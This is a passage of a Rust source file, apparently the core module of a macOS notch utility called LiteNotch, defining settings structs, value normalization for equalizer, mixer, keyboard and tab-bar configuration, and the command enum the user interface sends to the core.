//! The application core: owns every module, routes inputs to them, wires the
//! cross-module rules (focus silences low-priority notifications, agent events
//! become notifications, …) and produces the view model the shell renders.

use serde::{Deserialize, Serialize};

use crate::agent::connector::Agent;
use crate::agent::hooks::truncate_chars;
use crate::agent::{
    sanitize, AgentConfig, AgentSession, AgentStatus, Agents, Decision, HookEvent, HookKind,
    HookOutcome, PermissionRequest, Resolved,
};
use crate::analytics::{
    day_index, Analytics, AnalyticsConfig, Feature, FeatureCount, PersistedAnalytics,
};
use crate::body::{Body, BodyConfig, BodyView, SavedBody, Which};
use crate::caffeine::{AwakeMode, Caffeine, CaffeineConfig, CaffeineEffect, LidState, PowerStatus};
use crate::calendar::{Calendar, CalendarAlert, CalendarConfig, CalendarView, EventInput};
use crate::clipboard::{
    ClipCapture, ClipKind, ClipboardConfig, ClipboardHistory, PersistedClipboard,
};
use crate::countdown::{Countdown, TimerRun, TimerView};
use crate::day::{self, DayConfig, DayView};
use crate::media::{Media, MediaCommand, NowPlaying};
use crate::meeting::{AgendaInput, Meeting, MeetingEvent, MeetingRun, MeetingView, SavedAgenda};
use crate::notify::{
    BannerAction, Notification, NotificationCenter, NotificationInput, NotifyConfig, NotifyEvent,
    OpenTarget, Priority,
};
use crate::pomodoro::{Phase, Pomodoro, PomodoroConfig, PomodoroEvent, PomodoroStats, RunState};
use crate::update::{Release, Update, UpdateView};
use crate::usage::{local_day_start_ms, RateWindow, Usage, UsageRecord, UsageSnapshot, WebUsage};
use crate::wellness::{SavedWellness, SessionEvent, Wellness, WellnessConfig, WellnessView};
use std::collections::BTreeMap;

mod presentation;
use presentation::Peek;
pub use presentation::{
    LevelKind, PeekConfig, PeekKind, ThermalLevel, BREAK_LINES, EYE_LINES, EYE_MS, NUDGE_MS,
    PEEK_MS, STRETCH_LINES, WATER_LINES,
};

/// Version of the persisted file layout.
pub const PERSIST_VERSION: u32 = 1;

/// The title of the runtime's notice that an earlier run left sleep
/// disabled; its banner offers `BannerAction::RestoreSleep`.
pub const SLEEP_LEFT_DISABLED: &str = "Your Mac cannot sleep";

const CLIP_PREVIEW_CHARS: usize = 160;
const CLIP_VIEW_ITEMS: usize = 60;
/// File paths sent per file clip, for thumbnails.
const CLIP_VIEW_FILES: usize = 4;
const HISTORY_VIEW_ITEMS: usize = 30;
const ANALYTICS_VIEW_DAYS: u32 = 30;
/// Limits for notifications posted by other processes over the socket.
const EXTERNAL_TITLE_CHARS: usize = 120;
const EXTERNAL_BODY_CHARS: usize = 500;
const EXTERNAL_SOURCE_CHARS: usize = 40;
const EXTERNAL_MAX_TTL_SECS: u32 = 60;
/// Prefix of the group given to notifications read from other apps'
/// banners. Each gets a unique group, so none replaces another; the NUL
/// keeps any other sender from imitating it.
const SYSTEM_GROUP: &str = "\u{0}system-";
/// Notification sources only the core itself uses.
const RESERVED_SOURCES: &[&str] = &[
    "agent",
    "litenotch",
    "pomodoro",
    "meeting",
    "timer",
    "usage",
    "caffeine",
    "color",
    "calendar",
    "update",
];
/// How the "starting now" notice of a calendar event begins.
const CALENDAR_STARTING: &str = "Starting now";
/// Usage percentages that raise an alert, lowest first.
const USAGE_ALERT_LEVELS: [u8; 2] = [80, 95];

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct General {
    /// Keep clipboard history across restarts. Off by default because the
    /// history can contain secrets that were not marked as such.
    pub persist_clipboard: bool,
    /// Open the panel when the pointer rests on the notch.
    pub hover_to_expand: bool,
    /// Notify when a usage window passes 80 % and 95 %.
    pub usage_alerts: bool,
    /// Show the notch on every display instead of only the built-in one.
    pub all_screens: bool,
    /// On a display without a notch, shrink to the thin strip while it shows
    /// a full-screen app (a video, a full-screen terminal), as Shrink Always
    /// does. No effect beside a hardware notch.
    pub shrink_full_screen: bool,
    /// Look for a newer LiteNotch at start and once a day, which contacts
    /// GitHub. Off by default: the "Check for updates" button is the way
    /// to ask without it.
    pub check_updates: bool,
    /// A system-wide shortcut opens and closes the panel (a Carbon hot key in
    /// the shell, no permission). Off by default, since it takes the keys
    /// from every app.
    pub panel_shortcut: bool,
    /// Its keys, in the clipboard shortcut's form (`clipboard::normalize_shortcut`).
    pub panel_shortcut_key: String,
}

/// The panel shortcut's keys until the user picks others.
pub const DEFAULT_PANEL_SHORTCUT: &str = "ctrl+opt+n";
/// Used when the clipboard already took the default.
pub const FALLBACK_PANEL_SHORTCUT: &str = "ctrl+opt+m";

impl Default for General {
    fn default() -> Self {
        Self {
            persist_clipboard: false,
            hover_to_expand: true,
            usage_alerts: true,
            all_screens: false,
            shrink_full_screen: false,
            check_updates: false,
            panel_shortcut: false,
            panel_shortcut_key: DEFAULT_PANEL_SHORTCUT.to_owned(),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct MediaConfig {
    /// Show what is playing. Off also stops the now-playing helper process.
    pub enabled: bool,
    /// A ring around the artwork in the closed notch that fills as the
    /// song plays. Drawn by the shell; the core only keeps the choice.
    pub progress_ring: bool,
    /// Lyrics on the Music page, asked of lrclib.net (title, artist, album,
    /// length). Off by default: it is an outgoing request.
    pub lyrics: bool,
}

impl Default for MediaConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            progress_ring: true,
            lyrics: false,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum ThemeChoice {
    /// Follow the system's light / dark setting.
    #[default]
    System,
    Dark,
    Light,
}

/// How the notch is drawn. `Attached` hangs from the top edge in the
/// notch's own silhouette; `Island` is a capsule inside the menu bar, and
/// the toast and the open panel hang just below it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum NotchStyle {
    #[default]
    Attached,
    /// Saved as `floating` by earlier versions, which are still read.
    #[serde(alias = "floating")]
    Island,
}

/// How the closed notch and the toast are drawn.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum ClosedNotch {
    /// Black in every theme, so it reads as part of the hardware notch.
    #[default]
    Dark,
    /// Follows `theme`, like the open panel.
    Theme,
}

/// On a display without a notch, when the closed notch shrinks to a thin
/// strip at the top edge (the shell draws it; a hardware notch never
/// shrinks, since the shape must cover the camera).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum Shrink {
    /// Never: the original look.
    #[default]
    Off,
    /// While there is nothing to show.
    WhenEmpty,
    /// Whenever it is closed, except for a peek.
    Always,
}

/// What the open panel is drawn with. Glass is the macOS 26 Liquid Glass
/// material; the shell falls back to Solid where the system (or the SDK it
/// was built with) lacks it. The closed notch and the toast stay black in
/// either case so they blend into the hardware notch.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum Material {
    #[default]
    Solid,
    Glass,
}

pub const DEFAULT_ACCENT: &str = "#FF9E0A";

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Appearance {
    pub theme: ThemeChoice,
    /// `#RRGGBB` (upper case), `system` or `mono`; see `normalize_accent`.
    pub accent: String,
    pub notch_style: NotchStyle,
    pub closed_notch: ClosedNotch,
    pub material: Material,
    pub shrink: Shrink,
}

impl Default for Appearance {
    fn default() -> Self {
        Self {
            theme: ThemeChoice::System,
            accent: DEFAULT_ACCENT.into(),
            notch_style: NotchStyle::Attached,
            closed_notch: ClosedNotch::Dark,
            material: Material::Solid,
            shrink: Shrink::Off,
        }
    }
}

/// `#rrggbb` or `rrggbb` in any case as `#RRGGBB`; anything else is `None`.
pub fn normalize_hex(s: &str) -> Option<String> {
    let digits = s.trim().trim_start_matches('#');
    (digits.len() == 6 && digits.chars().all(|c| c.is_ascii_hexdigit()))
        .then(|| format!("#{}", digits.to_ascii_uppercase()))
}

/// Accents that are not one colour: `system` follows the operating
/// system's accent, `mono` is white on a dark panel and black on a light one.
pub const NAMED_ACCENTS: [&str; 2] = ["system", "mono"];

/// A named accent or `#RRGGBB`; anything else is the default.
pub fn normalize_accent(s: &str) -> String {
    let name = s.trim().to_ascii_lowercase();
    if NAMED_ACCENTS.contains(&name.as_str()) {
        return name;
    }
    normalize_hex(s).unwrap_or_else(|| DEFAULT_ACCENT.to_string())
}

/// Most colours remembered from the picker.
pub const MAX_COLORS: usize = 8;

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Settings {
    pub general: General,
    pub appearance: Appearance,
    pub media: MediaConfig,
    pub pomodoro: PomodoroConfig,
    pub clipboard: ClipboardConfig,
    pub notify: NotifyConfig,
    pub caffeine: CaffeineConfig,
    pub agent: AgentConfig,
    pub analytics: AnalyticsConfig,
    pub calendar: CalendarConfig,
    pub notch: NotchConfig,
    pub sound: SoundConfig,
    pub peek: PeekConfig,
    pub day: DayConfig,
    pub body: BodyConfig,
    pub notes: NotesConfig,
    pub mac: MacConfig,
    pub eq: EqConfig,
    pub mixer: MixerConfig,
    pub shelf: ShelfConfig,
    pub keyboard: KeyboardConfig,
    pub tab_bar: TabBarConfig,
    pub home: crate::home::HomeConfig,
    pub wellness: WellnessConfig,
}

/// The Utilities tab (saved as `mac`): free disk space, caches to clean, large downloads and
/// whether macOS has an update. All of it is the shell's; the core only
/// keeps the choice.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct MacConfig {
    /// Off by default: a tab most people do not need.
    pub enabled: bool,
    /// Off by default: list what `brew outdated` reports.
    pub brew: bool,
    /// Off by default: one line on the battery's capacity and cycles.
    pub battery_health: bool,
    /// Off by default: list `node_modules`, `target` and `.build` folders.
    pub build_folders: bool,
    /// The folder the shell looks in for them; absolute, or empty.
    pub build_root: String,
}

impl MacConfig {
    /// A path that cannot be kept exactly is dropped, not repaired.
    fn normalized(mut self) -> Self {
        let path = &self.build_root;
        if !path.starts_with('/')
            || path.len() > 1024
            || crate::agent::sanitize(path) != *path
            || path.chars().any(char::is_control)
        {
            self.build_root = String::new();
        }
        self
    }
}

/// The equalizer's preset; the shell holds each preset's band values.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EqPreset {
    #[default]
    Flat,
    BassBoost,
    Vocal,
    TrebleBoost,
    Loudness,
    /// Bands moved by hand; also any preset this build does not know, whose
    /// bands are kept as saved.
    #[serde(other)]
    Custom,
}

/// Bands of the equalizer: 32, 64, 125, 250, 500 Hz, 1, 2, 4, 8, 16 kHz.
pub const EQ_BANDS: usize = 10;
/// Each band is −`EQ_MAX_DB`…+`EQ_MAX_DB` dB, in whole dB.
pub const EQ_MAX_DB: i32 = 12;

/// Utilities › Equalizer: an equalizer on the Mac's whole sound output.
/// The shell does the audio; the core keeps the choice valid.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct EqConfig {
    /// Off by default: on, every app's sound runs through LiteNotch.
    pub enabled: bool,
    pub preset: EqPreset,
    /// dB per band, `EQ_BANDS` of them.
    pub bands: Vec<i32>,
}

impl Default for EqConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            preset: EqPreset::Flat,
            bands: vec![0; EQ_BANDS],
        }
    }
}

impl EqConfig {
    /// Exactly `EQ_BANDS` bands (missing ones 0 dB, extra dropped), each clamped.
    fn normalized(mut self) -> Self {
        self.bands.resize(EQ_BANDS, 0);
        for b in &mut self.bands {
            *b = (*b).clamp(-EQ_MAX_DB, EQ_MAX_DB);
        }
        self
    }
}

/// Most apps the volume mixer remembers; the oldest change goes first.
pub const MIXER_MAX_APPS: usize = 50;

/// One app's own sound in the volume mixer, kept across its quitting and
/// LiteNotch restarting. Keyed by bundle id, never pid.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct MixerApp {
    pub bundle_id: String,
    /// 0…100 %.
    pub level: u8,
    pub muted: bool,
    /// None: the system EQ (Utilities › Equalizer). `flat`: off for this
    /// app (left out of the system EQ). `custom`: its own `bands`.
    pub eq: Option<EqPreset>,
    /// dB per band for `custom`, exactly `EQ_BANDS`, each clamped; otherwise none.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub bands: Option<Vec<i32>>,
}

impl Default for MixerApp {
    fn default() -> Self {
        Self {
            bundle_id: String::new(),
            level: 100,
            muted: false,
            eq: None,
            bands: None,
        }
    }
}

/// Utilities › Volume mixer: what each app was set to. The shell taps;
/// the core keeps the list valid.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct MixerConfig {
    /// Oldest change first. A corrupt entry is dropped, not the whole list.
    #[serde(deserialize_with = "lenient_apps")]
    pub apps: Vec<MixerApp>,
}

fn lenient_apps<'de, D: serde::Deserializer<'de>>(d: D) -> Result<Vec<MixerApp>, D::Error> {
    let raw = Vec::<serde_json::Value>::deserialize(d).unwrap_or_default();
    Ok(raw
        .into_iter()
        .filter_map(|v| serde_json::from_value(v).ok())
        .collect())
}

impl MixerConfig {
    /// Valid bundle ids only, one entry each (the latest), none left at the
    /// defaults, at most `MIXER_MAX_APPS` (the newest).
    fn normalized(mut self) -> Self {
        let mut kept: Vec<MixerApp> = Vec::new();
        for mut a in self.apps.drain(..).rev() {
            a.level = a.level.min(100);
            // Custom keeps its bands only with exactly `EQ_BANDS`; else back to the system EQ.
            a.bands = match (a.eq, a.bands.take()) {
                (Some(EqPreset::Custom), Some(b)) if b.len() == EQ_BANDS => Some(
                    b.into_iter()
                        .map(|v| v.clamp(-EQ_MAX_DB, EQ_MAX_DB))
                        .collect(),
                ),
                _ => None,
            };
            if a.eq == Some(EqPreset::Custom) && a.bands.is_none() {
                a.eq = None;
            }
            let id = &a.bundle_id;
            let valid = !id.is_empty()
                && id.len() <= 255
                && id
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'));
            let default = a.level == 100 && !a.muted && a.eq.is_none();
            if valid && !default && !kept.iter().any(|k| k.bundle_id == a.bundle_id) {
                kept.push(a);
            }
        }
        kept.truncate(MIXER_MAX_APPS);
        kept.reverse();
        self.apps = kept;
        self
    }
}

/// Keys in the open panel (Settings › Keyboard). The shell reads them;
/// the core only keeps them valid.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct KeyboardConfig {
    /// Off (default): the keys work only after the panel shortcut opened
    /// it. On: also after a click opened it. Hover never takes the keys.
    pub keys_on_click: bool,
    pub prev_tab: String,
    pub next_tab: String,
    pub prev_page: String,
    pub next_page: String,
}

/// The defaults, in order: previous tab, next tab, previous page, next page.
pub const DEFAULT_NAV_KEYS: [&str; 4] = ["left", "right", "opt+up", "opt+down"];

/// A key in the panel in its one written form: modifiers (any, in the
/// clipboard shortcut's order) then an arrow, a letter or a digit.
pub fn normalize_nav_key(key: &str) -> Option<String> {
    let parts: Vec<&str> = key.split('+').collect();
    let (last, mods) = parts.split_last()?;
    let k = last.to_ascii_lowercase();
    let ok = ["left", "right", "up", "down"].contains(&k.as_str())
        || (k.len() == 1 && k.chars().all(|c| c.is_ascii_alphanumeric()));
    const ORDER: [&str; 4] = ["ctrl", "opt", "shift", "cmd"];
    let kept: Vec<&str> = ORDER.into_iter().filter(|o| mods.contains(o)).collect();
    if !ok || kept.len() != mods.len() {
        return None;
    }
    Some(
        kept.into_iter()
            .chain([k.as_str()])
            .collect::<Vec<_>>()
            .join("+"),
    )
}

impl Default for KeyboardConfig {
    fn default() -> Self {
        let [a, b, c, d] = DEFAULT_NAV_KEYS.map(str::to_owned);
        Self {
            keys_on_click: false,
            prev_tab: a,
            next_tab: b,
            prev_page: c,
            next_page: d,
        }
    }
}

impl KeyboardConfig {
    /// A key that cannot be read, or one used twice, puts all four back.
    fn normalized(mut self) -> Self {
        let keys: Vec<Option<String>> = [
            &self.prev_tab,
            &self.next_tab,
            &self.prev_page,
            &self.next_page,
        ]
        .map(|k| normalize_nav_key(k))
        .into();
        let unique = keys
            .iter()
            .enumerate()
            .all(|(i, k)| k.is_some() && !keys[..i].contains(k));
        let [a, b, c, d] = if unique {
            [0, 1, 2, 3].map(|i| keys[i].clone().unwrap_or_default())
        } else {
            DEFAULT_NAV_KEYS.map(str::to_owned)
        };
        (self.prev_tab, self.next_tab, self.prev_page, self.next_page) = (a, b, c, d);
        self
    }
}

/// The Notes tab, which reads and writes Apple Notes. The shell does all of
/// it through Notes' scripting; the core only keeps the choice.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct NotesConfig {
    /// Off by default: macOS asks whether LiteNotch may control Notes.
    pub enabled: bool,
}

/// The Shelf tab: files dropped on the notch, kept as references in the
/// shell's own file (`shelf.json` in the data directory). The core only
/// keeps the choice.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct ShelfConfig {
    /// Off by default: with it off a file dragged over the notch is not taken.
    pub enabled: bool,
}

/// A page the tab bar can show (`Tab` minus Inbox and Settings, which are
/// fixed on the right).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum BarPage {
    Home,
    Music,
    Timer,
    Clipboard,
    Agents,
    Calendar,
    Notes,
    Mac,
    Wellness,
    Shelf,
    /// Saved by a newer version; dropped when loaded.
    #[serde(other)]
    Unknown,
}

pub const BAR_PAGES: [BarPage; 10] = [
    BarPage::Home,
    BarPage::Music,
    BarPage::Timer,
    BarPage::Clipboard,
    BarPage::Agents,
    BarPage::Calendar,
    BarPage::Notes,
    BarPage::Shelf,
    BarPage::Wellness,
    BarPage::Mac,
];

/// A one-click switch on the right of the tab bar. Only behaviour the core
/// already has: keep awake (`caffeine_toggle`) and focus (`pomodoro_toggle`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum BarToggle {
    KeepAwake,
    Focus,
    #[serde(other)]
    Unknown,
}

pub const BAR_TOGGLES: [BarToggle; 2] = [BarToggle::KeepAwake, BarToggle::Focus];
/// The right side has room for this many beside pin, Inbox and Settings.
pub const MAX_BAR_TOGGLES: usize = 3;

/// Which pages the tab bar shows, in which order, and its quick switches.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct TabBarConfig {
    /// Every page, each once, in the bar's order.
    pub pages: Vec<BarPage>,
    /// Pages left out of the bar (still reached from its "more" menu).
    /// Never Home.
    pub hidden: Vec<BarPage>,
    /// The switches shown, in order, at most `MAX_BAR_TOGGLES`.
    pub toggles: Vec<BarToggle>,
}

impl Default for TabBarConfig {
    /// Today's tabs: every page, Keep awake only.
    fn default() -> Self {
        Self {
            pages: BAR_PAGES.to_vec(),
            hidden: Vec::new(),
            toggles: vec![BarToggle::KeepAwake],
        }
    }
}

impl TabBarConfig {
    /// Unknown and repeated entries dropped, missing pages added at the end.
    pub fn normalized(self) -> Self {
        let mut pages: Vec<BarPage> = Vec::new();
        for p in self.pages.into_iter().chain(BAR_PAGES) {
            if p != BarPage::Unknown && !pages.contains(&p) {
                pages.push(p);
            }
        }
        let mut hidden: Vec<BarPage> = Vec::new();
        for p in self.hidden {
            if !matches!(p, BarPage::Home | BarPage::Unknown) && !hidden.contains(&p) {
                hidden.push(p);
            }
        }
        let mut toggles: Vec<BarToggle> = Vec::new();
        for t in self.toggles {
            if t != BarToggle::Unknown && !toggles.contains(&t) && toggles.len() < MAX_BAR_TOGGLES {
                toggles.push(t);
            }
        }
        Self {
            pages,
            hidden,
            toggles,
        }
    }
}

/// The system alert sounds a timer can end with.
pub const SOUNDS: [&str; 14] = [
    "Basso",
    "Blow",
    "Bottle",
    "Frog",
    "Funk",
    "Glass",
    "Hero",
    "Morse",
    "Ping",
    "Pop",
    "Purr",
    "Sosumi",
    "Submarine",
    "Tink",
];
pub const DEFAULT_SOUND: &str = "Glass";

/// `name` as one of `SOUNDS`, if it is one.
pub fn known_sound(name: &str) -> Option<&'static str> {
    SOUNDS.iter().copied().find(|s| *s == name)
}

/// A sound when a countdown timer, a focus session or a break ends.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct SoundConfig {
    pub enabled: bool,
    /// One of `SOUNDS`.
    pub name: String,
}

impl Default for SoundConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            name: DEFAULT_SOUND.into(),
        }
    }
}

impl SoundConfig {
    fn normalized(self) -> Self {
        Self {
            name: known_sound(&self.name).unwrap_or(DEFAULT_SOUND).into(),
            ..self
        }
    }
}

/// The running activities the closed notch can show, in the default order:
/// a microphone or camera in use (a privacy sign that a call must not push
/// out), then what other people are waiting on, then what the user timed,
/// then what merely is on.
pub const LIVE_ORDER: [ActivityKind; 11] = [
    ActivityKind::Mic,
    ActivityKind::Camera,
    ActivityKind::Meeting,
    ActivityKind::Calendar,
    ActivityKind::Timer,
    ActivityKind::Pomodoro,
    ActivityKind::Media,
    ActivityKind::Caffeine,
    ActivityKind::Agent,
    ActivityKind::Day,
    ActivityKind::Body,
];

/// What the closed notch shows when several things are running.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct NotchConfig {
    /// The running activities, most important first. Always all of
    /// `LIVE_ORDER`, each once.
    pub order: Vec<ActivityKind>,
    /// Activities never shown in the closed notch (they stay on Home).
    pub hidden: Vec<ActivityKind>,
    /// Show the second activity beside the first.
    pub two_places: bool,
    /// A dot while an agent is waiting for the user.
    pub waiting_dot: bool,
    /// Without a hardware notch: the number of waiting sessions after the
    /// dot, while more than one waits. Off by default.
    pub waiting_count: bool,
    /// Show `ActivityKind::Mic` while a microphone is in use. Off by default.
    pub mic_in_use: bool,
    /// Show `ActivityKind::Camera` while a camera is in use. Off by default.
    pub camera_in_use: bool,
}

impl Default for NotchConfig {
    fn default() -> Self {
        Self {
            order: LIVE_ORDER.to_vec(),
            hidden: Vec::new(),
            two_places: true,
            waiting_dot: true,
            waiting_count: false,
            mic_in_use: false,
            camera_in_use: false,
        }
    }
}

impl NotchConfig {
    /// A usable config from whatever was sent or saved: unknown and repeated
    /// entries dropped, missing activities added after it. The microphone
    /// and camera go first instead: orders saved before they existed must
    /// not rank a privacy sign last.
    pub fn normalized(mut self) -> Self {
        let privacy = [ActivityKind::Mic, ActivityKind::Camera]
            .into_iter()
            .filter(|k| !self.order.contains(k));
        let mut order: Vec<ActivityKind> = Vec::new();
        for kind in privacy.chain(self.order.iter().copied()).chain(LIVE_ORDER) {
            if LIVE_ORDER.contains(&kind) && !order.contains(&kind) {
                order.push(kind);
            }
        }
        self.order = order;
        let mut hidden: Vec<ActivityKind> = Vec::new();
        for kind in &self.hidden {
            if LIVE_ORDER.contains(kind) && !hidden.contains(kind) {
                hidden.push(*kind);
            }
        }
        self.hidden = hidden;
        self
    }
}

/// What is written to disk.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Persisted {
    pub version: u32,
    pub settings: Settings,
    pub pomodoro: PomodoroStats,
    pub analytics: PersistedAnalytics,
    pub clipboard: Option<PersistedClipboard>,
    pub meeting: Option<SavedAgenda>,
    /// Colours picked from the screen, newest first.
    pub colors: Vec<String>,
    /// The countdown timer's last length.
    pub timer_secs: Option<u32>,
    /// Wellness history by day number; its own section, never analytics.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub wellness: Option<SavedWellness>,
    /// The body gauges' levels, so a restart does not reset them.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub gauges: Option<SavedBody>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Tab {
    Home,
    Music,
    Timer,
    Clipboard,
    Agents,
    Inbox,
    Settings,
    Calendar,
    Notes,
    Mac,
    Wellness,
    Shelf,
}

/// Everything the shell can ask for. Serialized as `{"cmd": "...", ...}`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "cmd", rename_all = "snake_case")]
pub enum Command {
    PomodoroToggle,
    /// Pause a running focus session; nothing otherwise.
    PomodoroPause,
    /// Play a sound once, so the user can hear it while choosing.
    SoundPreview {
        name: String,
    },
    PomodoroSkip,
    PomodoroReset,
    ClipCopy {
        id: u64,
    },
    /// Copy an item back without its formatting.
    ClipCopyPlain {
        id: u64,
    },
    ClipPin {
        id: u64,
        pinned: bool,
    },
    ClipRemove {
        id: u64,
    },
    ClipClear,
    ClipQuery {
        query: String,
    },
    NotifyDismissBanner,
    NotifyDismiss {
        id: u64,
    },
    NotifyMarkRead,
    /// One notification was opened, so it has been read.
    NotifyOpened {
        id: u64,
    },
    NotifyClear,
    Media {
        action: MediaCommand,
    },
    /// Jumps to a position in the track that is playing.
    /// The Music page's lyrics view is on screen (`on`) or not.
    LyricsShow {
        on: bool,
    },
    /// Ask again for the playing track's lyrics after a failure.
    LyricsRetry,
    MediaSeek {
        secs: f64,
    },
    /// Sets the countdown timer's length (stops it).
    TimerSet {
        secs: u32,
    },
    /// Start, pause or resume the countdown.
    TimerToggle,
    TimerReset,
    /// Adds time to the countdown.
    TimerAdd {
        secs: u32,
    },
    MeetingLoad {
        preset: String,
    },
    /// Replaces the agenda (only while no meeting is running).
    MeetingSet {
        title: String,
        items: Vec<AgendaInput>,
    },
    /// Start, pause or resume.
    MeetingToggle,
    /// Finish the current item and go to the next.
    MeetingNext,
    MeetingReset,
    /// A colour sampled from the screen, as `#RRGGBB`.
    ColorPicked {
        hex: String,
    },
    /// A banner another app posted, read by the shell from the screen.
    NotifySystem {
        app: String,
        title: String,
        body: String,
    },
    /// The next events in the system's calendars, read by the shell. The
    /// whole list each time: it replaces what was known.
    CalendarEvents {
        events: Vec<EventInput>,
    },
    /// One event in full, read by the shell when the user opened it in the
    /// Calendar tab. Replaces any event shown before.
    CalendarDetail {
        detail: Box<crate::calendar::EventDetailInput>,
    },
    /// The Calendar tab went back to its list.
    CalendarDetailClose,
    /// Every event from `from_ms` to `to_ms`, for the Calendar tab to
    /// scroll through, past days included. Replaces the window before.
    CalendarRange {
        from_ms: u64,
        to_ms: u64,
        events: Vec<EventInput>,
    },
    /// The Calendar tab closed: its window is let go.
    CalendarRangeClose,
    AgentDecide {
        request_id: String,
        decision: Decision,
    },
    /// The user went to this session (clicked it, or brought its terminal
    /// window forward): it no longer needs the waiting dot.
    AgentSeen {
        session_id: String,
    },
    /// Read what sessions did and said last from their transcripts: one
    /// session (its page opened, or the re-read button; it stays open and is
    /// read again on each of its hook events) or, with none, every session
    /// (the list opened).
    AgentActivity {
        #[serde(default)]
        session_id: Option<String>,
    },
    /// The session page closed: stop reading it on hook events.
    AgentActivityClose,
    /// The app now in front (its bundle id), so the closed notch can show
    /// the usage gauges of the AI app the user is working in.
    FrontApp {
        bundle_id: Option<String>,
        /// The device of the tab in front (`ttys003`), when the shell could
        /// ask the terminal (Terminal, iTerm2, control already allowed).
        #[serde(default)]
        tty: Option<String>,
        /// The folder name read from the front editor window's title (VS
        /// Code, with Accessibility already allowed); `""` for a window known
        /// to have none of the sessions' folders. Memory only, never logged.
        #[serde(default)]
        window: Option<String>,
    },
    /// What Anthropic's usage endpoint answered for Claude Code's own login
    /// (the terminal's account): the body, or why there is none. The token
    /// stays in the shell.
    ClaudeOauthUsage {
        body: Option<String>,
        error: Option<String>,
    },
    /// What Antigravity's local process answered for its quota summary.
    /// Its access token stays in the shell.
    AntigravityQuota {
        body: String,
    },
    /// Antigravity's permission preset (`AGENT_PERMISSION_PRESET_TURBO`, …),
    /// read from its local process with the quota.
    AntigravityPermissions {
        preset: String,
    },
    /// What claude.ai answered for one of `agent.web_accounts`: the body of
    /// its usage answer, or why there is none. The session key stays in
    /// the shell.
    ClaudeWebUsage {
        account: String,
        body: Option<String>,
        error: Option<String>,
    },
    /// The user asked whether a newer LiteNotch exists.
    UpdateCheck,
    /// The user answered the questions of a pending `AskUserQuestion`.
    AgentAnswer {
        request_id: String,
        answers: Vec<Vec<String>>,
    },
    CaffeineToggle,
    CaffeineActivate {
        mode: AwakeMode,
        duration_secs: Option<u32>,
    },
    CaffeineLid {
        on: bool,
    },
    SetSettings {
        settings: Box<Settings>,
    },
    PanelOpened,
    TabOpened {
        tab: Tab,
    },
    AnalyticsClear,
    /// "Delete history"; turning wellness off keeps it.
    WellnessClear,
    /// The system time zone's offset from UTC, for day boundaries.
    SetUtcOffset {
        secs: i32,
    },
    /// Re-send the view model.
    Refresh,
    /// The screen locked or slept (`true`), or the user is back. Eye
    /// breaks are skipped and the gauges stand still while away.
    ScreenAway {
        away: bool,
    },
    /// The battery's charge and whether the charger is in, sent by the
    /// shell on the system's power-source change notice (no polling).
    PowerStatus {
        percent: u8,
        plugged: bool,
    },
    /// The default output device's name, sent by the shell on CoreAudio's
    /// change notice (no polling).
    AudioOutput {
        name: String,
    },
    /// macOS's thermal state, sent by the shell on its change notice; the
    /// first one is the baseline.
    Thermal {
        level: ThermalLevel,
    },
    /// Volume or brightness is now `pct` (0..=100): the shell applied a
    /// volume or brightness key, or CoreAudio said the volume changed.
    /// Shown as a level peek while `peek.level_hud` is on.
    Level {
        kind: LevelKind,
        pct: u8,
        #[serde(default)]
        muted: bool,
    },
    /// Whether any input device is running, on CoreAudio's change notice.
    MicInUse {
        on: bool,
    },
    /// Whether any camera is running, on CoreMediaIO's change notice.
    CameraInUse {
        on: bool,
    },
    /// A cup of water: fills the water gauge, less if the last cup was
    /// recent (`body::water_gain`).
